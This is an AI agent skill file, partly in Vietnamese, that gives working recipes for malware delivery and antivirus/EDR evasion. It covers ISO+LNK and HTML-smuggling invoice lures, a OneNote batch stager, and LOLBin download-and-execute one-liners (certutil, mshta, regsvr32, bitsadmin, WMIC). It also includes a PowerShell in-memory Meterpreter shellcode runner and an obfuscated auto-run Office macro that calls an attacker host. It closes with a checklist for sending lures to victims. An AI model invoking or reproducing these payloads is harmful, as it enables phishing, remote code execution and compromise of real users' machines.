---
name: payload-craft
description: "Invoke this skill when standard EXE payloads are blocked by AV/EDR. Creates evasive payload containers: ISO+LNK (bypass MotW), HTML Smuggling (bypass email gateway), OneNote embed, Office macro with obfuscation, LOLBins stagers, and process injection shellcode. Use instead of plain msfvenom when target has endpoint protection."
---

# payload-craft: AV/EDR bypass payload containers

## Chọn container theo tình huống

```
Email delivery, modern Windows 10/11  → Section A (ISO + LNK)
Email gateway blocks attachments       → Section B (HTML Smuggling)
Target dùng Office/OneNote             → Section C (OneNote embed)
Need fileless (no disk write)          → Section D (LOLBins stager)
Got RCE but shell dies from EDR        → Section E (Shellcode injection)
Office macro old-school                → Section F (Macro + obfuscation)
```

---

## A. ISO + LNK (bypass Mark-of-the-Web)

**Why**: File từ internet có MotW tag → Windows cảnh báo. ISO mount không có MotW trên nội dung bên trong.

```bash
LHOST="ARTEX_PUBLIC_IP"
LPORT="8888"
OUTPUT_DIR="/workspace/payloads/iso"
mkdir -p $OUTPUT_DIR

# Bước 1: Tạo payload PS1 (PowerShell stager)
cat > $OUTPUT_DIR/update.ps1 << PSEOF
\$u='http://$LHOST:8080/stage2.ps1'
\$r=(New-Object Net.WebClient).DownloadString(\$u)
IEX \$r
PSEOF

# Bước 2: Tạo stage2 (actual Meterpreter loader — in memory, không ghi disk)
msfvenom-gen windows ps1 $LHOST $LPORT $OUTPUT_DIR/stage2.ps1

# Bước 3: Tạo LNK file bằng Python
python3 - << 'PYEOF'
import struct, os

# LNK binary format - minimal valid shortcut
def make_lnk(target_path, arguments, lnk_path, icon_path=None):
    """Build a minimal .lnk Shell Link Binary file"""
    
    # Header
    header = bytearray(76)
    header[0:4] = b'\x4c\x00\x00\x00'  # HeaderSize = 0x4C
    header[4:20] = bytes.fromhex('0114020000000000c000000000000046')  # CLSID
    # LinkFlags: HasLinkTargetIDList | HasLinkInfo | HasRelativePath | IsUnicode
    header[20:24] = struct.pack('<I', 0x000B0101)
    # FileAttributes: Normal
    header[24:28] = struct.pack('<I', 0x00000020)
    # Times (zero)
    header[28:68] = b'\x00' * 40
    # ShowCommand: SW_SHOWMINNOACTIVE (7) to hide window
    header[68:72] = struct.pack('<I', 7)
    # HotKey, Reserved
    header[72:76] = b'\x00' * 4
    
    # StringData: target + args as Unicode
    def encode_str(s):
        s_utf16 = s.encode('utf-16-le')
        return struct.pack('<H', len(s)) + s_utf16
    
    target_data   = encode_str(target_path)
    args_data     = encode_str(arguments)
    
    # Minimal IDList (empty)
    idlist = struct.pack('<H', 2) + b'\x00\x00'
    
    # Build full LNK
    lnk = bytes(header) + idlist + target_data + args_data
    
    with open(lnk_path, 'wb') as f:
        f.write(lnk)
    print(f"[+] LNK created: {lnk_path}")

# Powershell hidden launcher
make_lnk(
    target_path = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    arguments   = f"-ep bypass -w hidden -c \"IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8080/update.ps1')\"",
    lnk_path    = "/workspace/payloads/iso/Invoice-2024.lnk"
)

# Change icon to look like PDF
print("[*] Change icon in LNK to PDF/Excel using Windows or pylnk3")
PYEOF

# Bước 4: Tạo ISO
genisoimage -o /workspace/payloads/Invoice-Q4-2024.iso \
  -V "Invoice Q4-2024" \
  -J -r \
  $OUTPUT_DIR/ 2>/dev/null

ls -lh /workspace/payloads/Invoice-Q4-2024.iso
echo "[+] ISO payload ready"
echo "[*] Victim mounts ISO → thấy 'Invoice-2024.lnk' → click → powershell chạy ngầm"
```

---

## B. HTML Smuggling (bypass email gateway / file filter)

**Why**: Email gateway scan attachment. HTML file chứa JS tạo payload tại browser — gateway chỉ thấy HTML text, không thấy PE binary.

```python
#!/usr/bin/env python3
"""html-smuggling.py — embed payload vào HTML, JS giải mã và auto-download"""
import base64, os

PAYLOAD_PATH = "/workspace/payloads/stage2.exe"   # payload đã có
OUTPUT_PATH  = "/workspace/payloads/Invoice.html"
FILENAME     = "Invoice-Q4-2024.exe"

# Đọc payload và base64 encode
with open(PAYLOAD_PATH, "rb") as f:
    payload_b64 = base64.b64encode(f.read()).decode()

html = f"""<!DOCTYPE html>
<html>
<head><title>Invoice Q4-2024</title></head>
<body>
<h2>Invoice Q4-2024</h2>
<p>Your invoice is downloading automatically...</p>
<p>If download doesn't start, <a id="dl" href="#">click here</a>.</p>
<script>
// HTML Smuggling — payload assembled in browser memory
var filename = "{FILENAME}";
var b64 = "{payload_b64}";

function b64toBlob(b64Data, contentType) {{
    var byteChars = atob(b64Data);
    var byteArrays = [];
    for (var i = 0; i < byteChars.length; i += 512) {{
        var slice = byteChars.slice(i, i + 512);
        var byteNums = new Array(slice.length);
        for (var j = 0; j < slice.length; j++) {{
            byteNums[j] = slice.charCodeAt(j);
        }}
        byteArrays.push(new Uint8Array(byteNums));
    }}
    return new Blob(byteArrays, {{type: contentType}});
}}

var blob = b64toBlob(b64, "application/octet-stream");
var url = URL.createObjectURL(blob);

// Auto-download on page load
var a = document.createElement("a");
a.href = url;
a.download = filename;
document.body.appendChild(a);
a.click();

// Also wire up manual link
document.getElementById("dl").href = url;
document.getElementById("dl").download = filename;
</script>
</body>
</html>"""

with open(OUTPUT_PATH, "w") as f:
    f.write(html)

print(f"[+] HTML Smuggling payload: {OUTPUT_PATH}")
print(f"[*] Victim receives HTML email → browser auto-downloads {FILENAME}")
print(f"[*] Gateway sees: text/html content (no binary attachment)")
```

```bash
python3 /tmp/html-smuggling.py
ls -lh /workspace/payloads/Invoice.html
```

---

## C. OneNote (.one) embedded payload

**Why**: .one files bypass nhiều mail filter, macro disabled không ảnh hưởng. Victim "click to view" → chạy embedded script.

```python
#!/usr/bin/env python3
"""onenote-payload.py — tạo .one file với embedded bat/exe"""
# OneNote format phức tạp — dùng thư viện có sẵn hoặc template binary

import os, shutil

OUTPUT = "/workspace/payloads/Meeting-Notes.one"

# Thực tế: dùng tool nkobjects hoặc tạo thủ công từ template
# Placeholder hướng dẫn:
print("[*] OneNote payload options:")
print()
print("Option 1: Dùng one-lin3r (nếu có):")
print("  one-lin3r -p windows/x64/meterpreter/reverse_tcp -H LHOST -P LPORT")
print()
print("Option 2: Dùng onenote-attachment tool:")
print("  pip install onefile 2>/dev/null")
print()  
print("Option 3: Tạo thủ công (bat bên trong .one):")
print("  1. Tạo OneNote file mới")
print("  2. Insert → File Attachment → chọn update.bat")  
print("  3. Thêm hình 'Click here to view' đè lên attachment icon")
print("  4. Save → gửi file .one")
print()

# Tạo .bat payload đính vào
bat_content = f"""@echo off
powershell -ep bypass -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8080/update.ps1')"
"""
with open("/workspace/payloads/update.bat", "w") as f:
    f.write(bat_content)
print("[+] BAT stager ready: /workspace/payloads/update.bat")
print("[*] Đính kèm vào .one file thủ công trên Windows")
```

---

## D. LOLBins stager (Living off the Land — không dùng msfvenom)

**Why**: certutil, mshta, bitsadmin có trong mọi Windows. AV không block binary từ system32.

```bash
LHOST="ARTEX_PUBLIC_IP"
LPORT="8888"

# Serve payload
python3 -m http.server 8080 --directory /workspace/payloads/ &

echo "[*] LOLBin stagers — paste vào shell/RCE:"

# --- certutil (download & decode base64) ---
# 1. Convert payload to base64
base64 /workspace/payloads/stage2.exe > /workspace/payloads/stage2.b64
echo "certutil -urlcache -split -f http://$LHOST:8080/stage2.b64 C:\\Windows\\Temp\\s.b64 && certutil -decode C:\\Windows\\Temp\\s.b64 C:\\Windows\\Temp\\s.exe && C:\\Windows\\Temp\\s.exe"

# --- mshta (run HTA from URL — no file on disk if uses /stext) ---
echo "mshta http://$LHOST:8080/Invoice.hta"

# --- regsvr32 (COM scriptlet — AppLocker bypass) ---
cat > /workspace/payloads/payload.sct << 'SCTEOF'
<?XML version="1.0"?>
<scriptlet>
<registration progid="test" classid="{F0001111-0000-0000-0000-0000FEEDACDC}">
</registration>
<script language="JScript">
  var r = new ActiveXObject("WScript.Shell");
  r.Run('powershell -ep bypass -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(\'http://LHOST:8080/update.ps1\')"', 0, false);
</script>
</scriptlet>
SCTEOF
sed -i "s/LHOST/$LHOST/g" /workspace/payloads/payload.sct
echo "regsvr32 /s /n /u /i:http://$LHOST:8080/payload.sct scrobj.dll"

# --- bitsadmin (background transfer) ---
echo "bitsadmin /transfer job /download /priority high http://$LHOST:8080/stage2.exe C:\\Windows\\Temp\\s.exe && C:\\Windows\\Temp\\s.exe"

# --- PowerShell one-liners ---
echo "powershell -ep bypass -w hidden -enc $(echo -n "IEX(New-Object Net.WebClient).DownloadString('http://$LHOST:8080/update.ps1')" | iconv -t utf-16le | base64 -w 0)"

# --- WMIC (execute from URL — via xsl) ---
cat > /workspace/payloads/payload.xsl << 'XSLEOF'
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" version="1.0">
<output method="text"/>
<ms:script implements-prefix="ms" language="JScript">
<![CDATA[
var r = new ActiveXObject("WScript.Shell");
r.Run('powershell -ep bypass -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(\'http://LHOST:8080/update.ps1\')"', 0, false);
]]>
</ms:script>
<template match="/">
<value-of select="ms:eval('')"/>
</template>
</stylesheet>
XSLEOF
sed -i "s/LHOST/$LHOST/g" /workspace/payloads/payload.xsl
echo "wmic os get /format:\"http://$LHOST:8080/payload.xsl\""
```

---

## E. Shellcode injection (fileless — bypass EDR file scan)

```bash
# Bước 1: Tạo raw shellcode
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=$LHOST LPORT=$LPORT \
  -f raw -o /workspace/payloads/shell.bin

# Bước 2: Convert sang Python shellcode runner
python3 - << 'EOF'
import base64

with open("/workspace/payloads/shell.bin", "rb") as f:
    shellcode = f.read()

sc_b64 = base64.b64encode(shellcode).decode()

# PowerShell in-memory injection (VirtualAlloc + CreateThread)
ps1 = f"""
$sc = [System.Convert]::FromBase64String("{sc_b64}")
$buf = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($sc.Length)
[System.Runtime.InteropServices.Marshal]::Copy($sc, 0, $buf, $sc.Length)
$old = 0
$r = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    (([AppDomain]::CurrentDomain.GetAssemblies() | Where-Object {{ $_.GlobalAssemblyCache -and $_.Location.Split('\\\\')[-1].Equals('System.dll') }}).GetType('Microsoft.Win32.UnsafeNativeMethods').GetMethod('GetProcAddress', [Type[]]@([System.Runtime.InteropServices.HandleRef], [String]))).Invoke($null, @([System.Runtime.InteropServices.HandleRef]([System.Runtime.InteropServices.HandleRef]::new([IntPtr]::Zero, ([AppDomain]::CurrentDomain.GetAssemblies() | Where-Object {{ $_.GlobalAssemblyCache -and $_.Location.Split('\\\\')[-1].Equals('System.dll') }}).GetType('Microsoft.Win32.UnsafeNativeMethods').GetMethod('GetModuleHandle').Invoke($null, @("kernel32.dll")))), "VirtualProtect")), [IntPtr], [UInt32], [UInt32], [UInt32].MakeByRefType())
$r.Invoke($null, @($buf, [uint32]$sc.Length, [uint32]0x40, [ref]$old)) | Out-Null
$ht = [System.Threading.Thread]::new([System.Threading.ThreadStart][System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($buf, [System.Threading.ThreadStart]))
$ht.Start()
"""

with open("/workspace/payloads/inject.ps1", "w") as f:
    f.write(ps1)

print("[+] In-memory shellcode runner: /workspace/payloads/inject.ps1")
print("[*] Run: powershell -ep bypass -w hidden -f inject.ps1")
EOF

# Dùng Donut để convert EXE → shellcode (nếu cần inject vào process khác)
# donut skill → Section A
```

---

## F. Office macro với obfuscation

```python
#!/usr/bin/env python3
"""macro-obfuscate.py — VBA macro bypass basic AV signature"""
import random, string

LHOST = "ARTEX_IP"
LPORT = "8888"

def obf_string(s):
    """Split string thành Chr() concatenation"""
    return "&".join([f'Chr({ord(c)})' for c in s])

url = f"http://{LHOST}:8080/update.ps1"
cmd_parts = [
    "powershell",
    " -ep bypass",
    " -w hidden",
    f" -c \"IEX(New-Object Net.WebClient).DownloadString('{url}')\"",
]

var_names = [''.join(random.choices(string.ascii_lowercase, k=random.randint(5,10))) for _ in range(5)]

macro = f"""
' Auto-run macros
Sub AutoOpen()
    Call {var_names[0]}
End Sub

Sub Document_Open()
    Call {var_names[0]}
End Sub

Private Sub {var_names[0]}()
    Dim {var_names[1]} As String
    Dim {var_names[2]} As String
    Dim {var_names[3]} As Object
    
    {var_names[1]} = {obf_string('cmd.exe')}
    {var_names[2]} = {obf_string('/c ')} & {obf_string(' '.join(cmd_parts))}
    
    Set {var_names[3]} = CreateObject({obf_string('WScript.Shell')})
    {var_names[3]}.Run {var_names[1]} & {obf_string(' ')} & {var_names[2]}, 0, False
    Set {var_names[3]} = Nothing
End Sub
"""

with open("/workspace/payloads/macro_obf.vba", "w") as f:
    f.write(macro)

print("[+] Obfuscated macro: /workspace/payloads/macro_obf.vba")
print("[*] Mỗi lần chạy script này sẽ tạo macro khác (randomized var names)")
```

```bash
python3 /tmp/macro-obfuscate.py
cat /workspace/payloads/macro_obf.vba
```

---

## Checklist trước gửi payload

```
[ ] Listener đang chạy (MSF handler hoặc Sliver mTLS)
[ ] HTTP server phục vụ payload (python3 -m http.server 8080)
[ ] Test payload tự mình (sandbox VM) trước khi gửi
[ ] LHOST đúng (public IP hoặc domain nếu NAT)
[ ] Filename phù hợp context (Invoice, CV, Report, Patch...)
[ ] Extension double: "Invoice.pdf .exe" (space padding)
[ ] File size hợp lý (không phải 10KB "PDF")
```
